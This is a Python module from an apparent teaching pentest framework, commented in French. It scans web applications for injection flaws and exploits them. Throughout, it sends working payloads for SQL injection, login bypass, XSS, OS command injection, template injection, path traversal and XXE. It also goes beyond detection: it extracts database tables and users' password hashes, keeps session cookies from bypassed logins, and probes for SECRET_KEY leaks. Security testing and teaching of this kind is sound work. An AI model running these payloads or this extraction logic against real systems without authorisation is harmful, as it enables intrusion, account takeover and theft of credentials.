"""
Scanner d'injections (OWASP A05:2025 Injection), SANS sqlmap.

Principe commun (cours Lecture 3) : l'application place une donnée non fiable
dans un interpréteur (SQL, HTML/JS, shell, moteur de template, parseur XML,
système de fichiers). On envoie des entrées qui ont un sens POUR
L'INTERPRÉTEUR et on observe la réponse.

Pour chaque paramètre découvert par le crawler (GET et formulaires POST) :

  SQLi  1. error-based   : une quote casse la syntaxe -> message d'erreur SQL
        2. boolean-based : « AND 1=1 » renvoie la page normale, « AND 1=2 »
                           une page différente -> la condition est exécutée
        3. UNION-based   : on trouve le nombre de colonnes puis on EXTRAIT des
                           données (version du SGBD, tables, comptes)
        4. time-based    : SLEEP(3) / pg_sleep(3) -> réponse retardée
        5. contournement d'authentification : admin' --
  XSS   réfléchi (la charge revient non échappée) et stocké (elle revient
        en rechargeant la page)
  Commande OS : ;echo MARQUEUR  |  && ... -> le marqueur sort sans le « echo »
  SSTI  : {{7*191}} -> la page affiche 1337 (le template a calculé)
  Path traversal / LFI : ../../../../etc/passwd -> « root:x:0:0 »
  XXE   : entité externe SYSTEM "file:///etc/passwd" dans un document XML

Chaque payload est choisi pour être détectable sans ambiguïté (marqueur
aléatoire), pour limiter les faux positifs.
"""

import re
import time
from concurrent.futures import ThreadPoolExecutor

from core.context import get_context
from core.http import HttpClient
from core.module_base import AttackModule
from core.taxonomy import vuln, info
from core.webtest import marker, send, endpoint_list, injectable_params, short

SQL_ERRORS = re.compile(
    r"sql syntax|sqlite[_ ]?(error|exception|3\.)|unrecognized token|syntax error|near \"|"
    r"mysql_fetch|you have an error in your sql|warning: mysql|pg_query|psql:|postgresql.*error|"
    r"ora-\d{5}|odbc|sqlstate|unclosed quotation mark|quoted string not properly terminated|"
    r"incorrect syntax near|sqlexception|jdbc", re.I)
PASSWD_RE = re.compile(r"root:[x*]?:0:0:")
WININI_RE = re.compile(r"\[fonts\]|\[extensions\]", re.I)
LOGIN_FAIL = re.compile(r"fail|incorrect|invalid|wrong|erreur|refus|unknown|inconnu", re.I)

TRAVERSAL = ["../../../../../../../../etc/passwd", "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
             "....//....//....//....//....//etc/passwd", "/etc/passwd",
             "..\\..\\..\\..\\..\\..\\windows\\win.ini", "%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"]
XXE_BODIES = [
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    '<stockCheck><productId>&xxe;</productId></stockCheck>',
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>',
]


def _strip(html):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html))


class InjectionScanner(AttackModule):
    name = "injection_scanner"
    description = "Injections : SQLi (error/boolean/UNION/time + extraction), XSS réfléchi/stocké, commande OS, SSTI, path traversal, XXE"
    order = 40
    category = "Web - OWASP"
    options_schema = [
        {"name": "time_based", "label": "Tests time-based (plus lents)", "type": "checkbox", "default": True},
        {"name": "extract", "label": "Extraire des données (preuve SQLi)", "type": "checkbox", "default": True},
    ]

    def run(self, target, options):
        ctx = get_context(options, target)
        self.ctx = ctx
        self.options = options
        client = HttpClient(timeout=float(options.get("timeout", 8)))
        findings = []
        bases = ctx.get_web_bases(options, client)
        if not bases:
            return [info("Aucune application web à tester")]
        for base in bases:
            sm = ctx.get_sitemap(base, client)
            endpoints = endpoint_list(sm)
            ctx.log(f"Injection : {len(endpoints)} point(s) d'entrée sur {base}")
            jobs = [(ep, p) for ep in endpoints for p in injectable_params(ep[2])]
            with ThreadPoolExecutor(max_workers=6) as pool:
                for res in pool.map(lambda job: self._test_param(client.clone(), *job), jobs):
                    findings += res
            findings += self._auth_bypass(client, endpoints)
            findings += self._xxe(client, base)
            findings.append(info(f"Injection : {len(jobs)} paramètre(s) testé(s) sur {base}",
                                 "Paramètres GET et champs de formulaires découverts par le crawler.",
                                 "\n".join(f"{m.upper()} {short(u)} [{p}]" for (u, m, _, _), p in jobs)))
        return findings

    # ------------------------------------------------------------------
    def _test_param(self, client, ep, param):
        url, method, fields, page_url = ep
        out = []
        baseline = send(client, url, method, fields, page_url=page_url)
        for test in (self._sqli, self._xss, self._cmd, self._ssti, self._traversal):
            try:
                out += test(client, url, method, fields, page_url, param, baseline)
            except Exception as exc:      # un test qui plante n'arrête pas les autres
                self.ctx.log(f"{test.__name__} {short(url)} [{param}] : {exc}", "error")
        return out

    # ----------------------------- SQLi -------------------------------
    def _sqli(self, client, url, method, fields, page_url, param, baseline):
        orig = str(fields.get(param, "1"))
        loc = f"{method.upper()} {short(url)} paramètre « {param} »"
        base_err = bool(SQL_ERRORS.search(baseline.text))

        # 1. error-based
        for p in ("'", '"', orig + "'", orig + "')", "\\"):
            r = send(client, url, method, fields, param, p, page_url)
            m = SQL_ERRORS.search(r.text)
            if m and not base_err:
                proof = self._union_extract(client, url, method, fields, page_url, param, orig)
                excerpt = _strip(r.text[max(0, m.start() - 80): m.end() + 150])
                return [vuln("sqli", f"Injection SQL (error-based) - {short(url)} [{param}]",
                             description=f"{loc} : un caractère spécial casse la requête SQL et le SGBD "
                                         "renvoie son message d'erreur. La requête est construite par concaténation."
                                         + (" Exploitation UNION réussie : données extraites ci-dessous." if proof else ""),
                             evidence=f"Payload : {p}\nStatut : {r.status}\nRéponse : {excerpt}"
                                      + (f"\n\n--- Preuve d'exploitation (UNION) ---\n{proof}" if proof else ""),
                             url=url, parameter=param)]

        # 2. boolean-based
        pairs = [(f"{orig} AND 1=1", f"{orig} AND 1=2"),
                 (f"{orig}' AND '1'='1", f"{orig}' AND '1'='2"),
                 (f"{orig}' AND 1=1-- -", f"{orig}' AND 1=2-- -")]
        for t, f in pairs:
            rt = send(client, url, method, fields, param, t, page_url)
            rf = send(client, url, method, fields, param, f, page_url)
            same_true = rt.status == baseline.status and abs(len(rt.raw) - len(baseline.raw)) < 30
            diff_false = rf.status != rt.status or abs(len(rf.raw) - len(rt.raw)) > 30
            if same_true and diff_false and baseline.status == 200:
                proof = self._union_extract(client, url, method, fields, page_url, param, orig)
                return [vuln("sqli", f"Injection SQL (boolean-based) - {short(url)} [{param}]",
                             description=f"{loc} : la condition injectée est évaluée par la base "
                                         "(VRAI = page normale, FAUX = page différente).",
                             evidence=f"VRAI  : {t} -> {rt.status}, {len(rt.raw)} octets\n"
                                      f"FAUX  : {f} -> {rf.status}, {len(rf.raw)} octets\n"
                                      f"Référence : {baseline.status}, {len(baseline.raw)} octets"
                                      + (f"\n\n--- Preuve d'exploitation (UNION) ---\n{proof}" if proof else ""),
                             url=url, parameter=param)]

        # 4. time-based (MySQL / PostgreSQL / MSSQL)
        if self.options.get("time_based", True):
            for p in (f"{orig} AND SLEEP(3)", f"{orig}' AND SLEEP(3)-- -", f"{orig}';SELECT pg_sleep(3)--",
                      f"{orig}'; WAITFOR DELAY '0:0:3'--"):
                r = send(client, url, method, fields, param, p, page_url)
                if r.elapsed > baseline.elapsed + 2.7:
                    r2 = send(client, url, method, fields, param, p, page_url)   # confirmation
                    if r2.elapsed > baseline.elapsed + 2.7:
                        return [vuln("sqli", f"Injection SQL (time-based) - {short(url)} [{param}]",
                                     description=f"{loc} : la fonction de temporisation injectée retarde la réponse.",
                                     evidence=f"Payload : {p}\nRéférence {baseline.elapsed:.2f}s, "
                                              f"injecté {r.elapsed:.2f}s / {r2.elapsed:.2f}s",
                                     url=url, parameter=param)]
        return []

    def _union_extract(self, client, url, method, fields, page_url, param, orig):
        """UNION SELECT : nombre de colonnes, colonne affichée, puis extraction."""
        if not self.options.get("extract", True):
            return ""
        # Astuce anti-faux-positif : le marqueur est construit PAR LE SGBD
        # ('ab'||'cd' -> abcd). Si l'appli se contente de réafficher notre
        # payload (message d'erreur), on y lit « ab'||'cd », jamais « abcd ».
        concat = {"pipe": lambda *a: "||".join(a),
                  "func": lambda *a: "CONCAT(" + ",".join(a) + ")"}
        prefixes = ["0", "-1", "0'", "x')"]
        for style, cat in concat.items():
            for prefix in prefixes:
                suffix = "" if prefix in ("0", "-1") else "-- -"
                for n in range(1, 8):
                    mk = marker("u")
                    cols = ", ".join(cat(f"'{mk[:4]}'", f"'{mk[4:]}{i}'") for i in range(n))
                    r = send(client, url, method, fields, param, f"{prefix} UNION SELECT {cols}{suffix}", page_url)
                    shown = [i for i in range(n) if f"{mk}{i}" in r.text]
                    if shown:
                        return self._dump(client, url, method, fields, page_url, param,
                                          prefix, suffix, n, shown[0], cat)
        return ""

    def _dump(self, client, url, method, fields, page_url, param, prefix, suffix, n, col, cat):
        lines = [f"Colonnes : {n} (colonne {col + 1} affichée) - préfixe « {prefix} »"]

        def q(expr):
            a, b = marker("v"), marker("w")
            sel = ", ".join(cat(f"'{a[:3]}'", f"'{a[3:]}'", f"({expr})", f"'{b[:3]}'", f"'{b[3:]}'")
                            if i == col else "NULL" for i in range(n))
            rr = send(client, url, method, fields, param, f"{prefix} UNION SELECT {sel}{suffix}", page_url)
            m = re.search(re.escape(a) + r"(.*?)" + re.escape(b), rr.text, re.S)
            return m.group(1) if m else None

        for dbms, ver, tables in (
                ("SQLite", "sqlite_version()", "SELECT group_concat(name) FROM sqlite_master WHERE type='table'"),
                ("PostgreSQL", "version()", "SELECT string_agg(table_name, ',') FROM information_schema.tables WHERE table_schema='public'"),
                ("MySQL", "@@version", "SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()")):
            v = q(ver)
            if v:
                lines.append(f"SGBD : {dbms} {v}")
                t = q(tables) or ""
                lines.append(f"Tables : {t}")
                if dbms == "SQLite" and "users" in t.split(","):
                    schema = q("SELECT sql FROM sqlite_master WHERE name='users'") or ""
                    ucol = next((c for c in re.findall(r"(\w+)\s+TEXT", schema) if "user" in c or "name" in c), None)
                    pcol = next((c for c in re.findall(r"(\w+)\s+TEXT", schema) if "pass" in c), None)
                    if ucol and pcol:
                        dump = q(f"SELECT group_concat({ucol}||':'||{pcol}, ' ; ') FROM users")
                        lines.append(f"Comptes (users.{ucol}:{pcol}) : {dump}")
                        if dump and re.search(r":[0-9a-f]{32}\b", dump):
                            lines.append("-> mots de passe hachés en MD5 non salé (cassables par dictionnaire)")
                            self.ctx.data["md5_dump"] = dump
                break
        return "\n".join(lines)

    def _auth_bypass(self, client, endpoints):
        out = []
        for url, method, fields, page_url in endpoints:
            names = {k.lower(): k for k in fields}
            pwd = next((names[k] for k in names if "pass" in k), None)
            usr = next((names[k] for k in names if any(x in k for x in ("user", "login", "mail", "name"))), None)
            if method != "post" or not pwd or not usr:
                continue
            c = client.clone()
            c.cookies.clear()
            fail = send(c, url, method, dict(fields, **{usr: "aas_nobody", pwd: "aas_bad"}), page_url=page_url)
            for payload in ("admin' -- ", "admin'-- -", "' OR '1'='1' -- ", "' OR 1=1-- -", "admin' #"):
                c = client.clone()
                c.cookies.clear()
                r = send(c, url, method, dict(fields, **{usr: payload, pwd: "aas_bad"}), page_url=page_url)
                redir = r.status in (301, 302, 303)
                # succès = réponse différente de l'échec de référence. Si les deux
                # redirigent, on compare la destination (login renvoyé vs zone privée).
                ok = (redir and (r.status != fail.status
                                 or r.header("location") != fail.header("location"))) or \
                     (r.status == 200 and fail.status != 200 and not LOGIN_FAIL.search(_strip(r.text)))
                if ok:
                    self.ctx.add_credentials(url, payload, "(injection SQL)", c.cookies)
                    out.append(vuln("sqli_auth_bypass", f"Contournement de l'authentification par injection SQL - {short(url)}",
                                    description=f"Le champ « {usr} » est injectable : « {payload} » commente la "
                                                "vérification du mot de passe (cas 3 du cours : "
                                                "SELECT * FROM users WHERE user='admin' -- ' AND password=...).",
                                    evidence=f"Payload {usr} = {payload!r} / {pwd} = 'aas_bad'\n"
                                             f"Échec normal : {fail.status} | Avec injection : {r.status} "
                                             f"{r.header('location')}\nCookies obtenus : {c.cookies}",
                                    url=url, parameter=usr))
                    break
        return out

    # ----------------------------- XSS --------------------------------
    def _xss(self, client, url, method, fields, page_url, param, baseline):
        mk = marker("x")
        payloads = [f"<script>{mk}</script>", f"\"><svg/onload={mk}>", f"'><img src=x onerror={mk}>",
                    f"<details open ontoggle={mk}>"]
        for p in payloads:
            r = send(client, url, method, fields, param, p, page_url)
            # Un reflet n'est exploitable que si le navigateur interprète la
            # réponse comme du HTML (un JSON ou du text/plain ne s'exécute pas).
            ctype = r.header("content-type", "text/html").lower()
            if p in r.text and "html" in ctype:
                kind = "xss_reflected"
                title = "XSS réfléchi"
                # stocké ? on recharge la page sans le paramètre
                if method == "post":
                    again = client.get(page_url or url)
                    if p in again.text:
                        kind, title = "xss_stored", "XSS stocké (persistant)"
                return [vuln(kind, f"{title} - {short(url)} [{param}]",
                             description=f"La valeur du paramètre « {param} » est réinsérée dans la page HTML sans "
                                         "encodage : le navigateur exécuterait le JavaScript injecté (vol de cookie, "
                                         "keylogger, faux formulaire...)."
                                         + (" La charge est enregistrée et servie à tous les visiteurs." if kind == "xss_stored" else ""),
                             evidence=f"Payload : {p}\nRetrouvé tel quel dans la réponse ({r.status}).",
                             url=url, parameter=param)]
        return []

    # ------------------------ Commande OS -----------------------------
    def _cmd(self, client, url, method, fields, page_url, param, baseline):
        orig = str(fields.get(param, ""))
        mk = marker("c")
        for sep in (";", "|", "&&", "||", "`", "$("):
            payload = f"{orig}{sep}echo {mk}" + (")" if sep == "$(" else "`" if sep == "`" else "")
            r = send(client, url, method, fields, param, payload, page_url)
            if mk in r.text and f"echo {mk}" not in r.text:
                follow = send(client, url, method, fields, param, f"{orig};id", page_url)
                uid = re.search(r"uid=\d+\([^)]*\)[^<\n]*", follow.text)
                return [vuln("cmd_injection", f"Injection de commande OS - {short(url)} [{param}]",
                             description=f"Le paramètre « {param} » est passé à un shell : le séparateur « {sep} » "
                                         "permet d'exécuter une seconde commande sur le serveur.",
                             evidence=f"Payload : {payload}\nLe marqueur {mk} a été affiché par la commande echo."
                                      + (f"\nCommande « id » : {uid.group(0)}" if uid else ""),
                             url=url, parameter=param)]
        return []

    # ----------------------------- SSTI -------------------------------
    def _ssti(self, client, url, method, fields, page_url, param, baseline):
        if "1337" in baseline.text:
            return []
        for p in ("{{7*191}}", "${7*191}", "<%= 7*191 %>", "#{7*191}"):
            r = send(client, url, method, fields, param, p, page_url)
            if "1337" in r.text and p not in r.text:
                leak = send(client, url, method, fields, param, "{{config}}", page_url)
                secret = re.search(r"SECRET_KEY[^,}<]*", leak.text)
                return [vuln("ssti", f"Injection de template côté serveur (SSTI) - {short(url)} [{param}]",
                             description=f"L'expression « {p} » a été évaluée par le moteur de template (7*191 = 1337). "
                                         "Sur Jinja2/Twig, cela mène à l'exécution de code sur le serveur.",
                             evidence=f"Payload : {p} -> « 1337 » dans la réponse"
                                      + (f"\n{{{{config}}}} -> {secret.group(0)}" if secret else ""),
                             url=url, parameter=param)]
        return []

    # ------------------------ Path traversal --------------------------
    def _traversal(self, client, url, method, fields, page_url, param, baseline):
        val = str(fields.get(param, ""))
        if not (re.search(r"file|path|page|doc|template|inc|dir|folder|img|download|name", param, re.I)
                or re.search(r"\.\w{2,4}$", val)):
            return []
        for p in TRAVERSAL:
            r = send(client, url, method, fields, param, p, page_url)
            if PASSWD_RE.search(r.text) or WININI_RE.search(r.text):
                return [vuln("path_traversal", f"Path traversal / LFI - {short(url)} [{param}]",
                             description=f"Le paramètre « {param} » est utilisé comme chemin de fichier sans "
                                         "normalisation : « ../ » permet de sortir du dossier prévu et de lire "
                                         "n'importe quel fichier lisible par le serveur.",
                             evidence=f"Payload : {p}\nContenu obtenu :\n{r.text[:400]}",
                             url=url, parameter=param)]
        return []

    # ----------------------------- XXE --------------------------------
    def _xxe(self, client, base):
        out = []
        candidates = set(self.ctx.data.get("post_endpoints", [])) | set(self.ctx.data.get("api_paths", []))
        for f in self.ctx.get_sitemap(base, client).forms:
            if f["method"] == "post":
                candidates.add(f["url"])
        # endpoints XML courants, pour rester efficace même sans web_recon en amont
        for path in ("/api/stock", "/api/xml", "/xml", "/soap", "/api/import", "/upload"):
            candidates.add(base + path)
        for url in sorted(c for c in candidates if c.startswith(base)):
            for body in XXE_BODIES:
                r = client.post(url, data=body, headers={"Content-Type": "application/xml"})
                if PASSWD_RE.search(r.text):
                    out.append(vuln("xxe", f"XML External Entity (XXE) - {short(url)}",
                                    description="Le parseur XML résout les entités externes : une entité "
                                                "SYSTEM \"file:///etc/passwd\" est remplacée par le contenu du fichier "
                                                "(lecture de fichiers, SSRF, voire déni de service « billion laughs »).",
                                    evidence=f"Corps envoyé :\n{body}\n\nRéponse :\n{r.text[:400]}", url=url))
                    break
        return out
